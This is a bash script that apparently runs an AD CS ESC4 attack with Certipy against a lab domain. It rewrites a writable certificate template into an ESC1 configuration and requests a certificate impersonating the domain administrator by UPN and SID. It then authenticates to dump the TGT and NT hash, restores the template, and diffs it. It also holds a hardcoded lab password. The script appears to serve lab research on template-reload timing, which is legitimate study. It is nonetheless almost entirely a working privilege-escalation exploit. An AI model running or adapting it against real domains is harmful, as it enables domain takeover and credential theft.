#!/usr/bin/env bash
# esc4-linux.sh - ESC4 from Linux with Certipy v5.1.0.
#
# Sequence, all timestamped so the CA template-reload timing (open question 4)
# can be read off the log:
#   1. enumerate (find -vulnerable)
#   2. save the template configuration to before.json
#   3. rewrite it with -write-default-configuration -force        <- T0
#   4. attempt a request with a supplied UPN and SID every 15 s until it issues
#   5. authenticate, then dump the TGT and the NT hash
#   6. restore from before.json
#   7. save after.json and diff it against before.json
#
# Run on Kali as the kali user. Output is the attack transcript.
set -u
export PATH=$HOME/.local/bin:$PATH
W=/tmp/esc4
mkdir -p "$W"
cd "$W" || exit 1

U=alice@lab.local
P='P@ssw0rd-alice'
DC=10.0.0.10
CA=10.0.0.11
TPL=ESC4-Writable
UPN=administrator@lab.local
SID=S-1-5-21-1111111111-2222222222-3333333333-500
COMMON="-u $U -p $P -dc-ip $DC -ns $DC"

ts() { date '+%H:%M:%S'; }
say() { printf '\n[%s] ==== %s ====\n' "$(ts)" "$*"; }

say "0. enumeration as alice (ESC4 finding)"
certipy find $COMMON -vulnerable -stdout 2>&1 | sed -n '/ESC4-Writable/,/^$/p' | head -45

rm -f before.json after.json ESC4-Writable.json esc4-admin.pfx

say "1. baseline configuration -> before.json"
certipy template $COMMON -template "$TPL" -save-configuration before.json 2>&1
echo "--- before.json ---"
cat before.json

say "2. rewrite to the Certipy ESC1 default configuration"
T0=$(date +%s)
echo "T0 rewrite start: $(ts)"
certipy template $COMMON -template "$TPL" -write-default-configuration -force 2>&1
echo "T0 rewrite end:   $(ts)"

say "3. request with a supplied UPN and SID, retry every 15 s"
ATTEMPT=0
ISSUED=0
while [ $ATTEMPT -lt 16 ]; do
    ATTEMPT=$((ATTEMPT+1))
    rm -f esc4-admin.pfx
    OUT=$(certipy req $COMMON -target $CA -ca LAB-CA01-CA -template "$TPL" \
            -upn "$UPN" -sid "$SID" -out esc4-admin.pfx 2>&1)
    echo "--- attempt $ATTEMPT at $(ts) ---"
    printf '%s\n' "$OUT"
    if printf '%s' "$OUT" | grep -q "Wrote certificate and private key"; then
        ISSUED=1
        echo "RELOAD_RESULT: issued on attempt $ATTEMPT, $(( $(date +%s) - T0 )) seconds after T0"
        break
    fi
    sleep 15
done
[ $ISSUED -eq 0 ] && echo "RELOAD_RESULT: never issued in 16 attempts"

say "4. authenticate with the certificate"
certipy auth -pfx esc4-admin.pfx -dc-ip $DC -ns $DC 2>&1

say "5. restore from before.json"
certipy template $COMMON -template "$TPL" -write-configuration before.json -no-save -force 2>&1
echo "restore end: $(ts)"

rm -f after.json

say "6. save after.json and diff"
certipy template $COMMON -template "$TPL" -save-configuration after.json 2>&1
echo "--- diff before.json after.json (empty means identical) ---"
diff before.json after.json && echo "DIFF: identical"

say "7. re-enumerate: the ESC4 finding only, no ESC1"
certipy find $COMMON -vulnerable -stdout 2>&1 | sed -n '/ESC4-Writable/,/^$/p' | head -25

say "done"
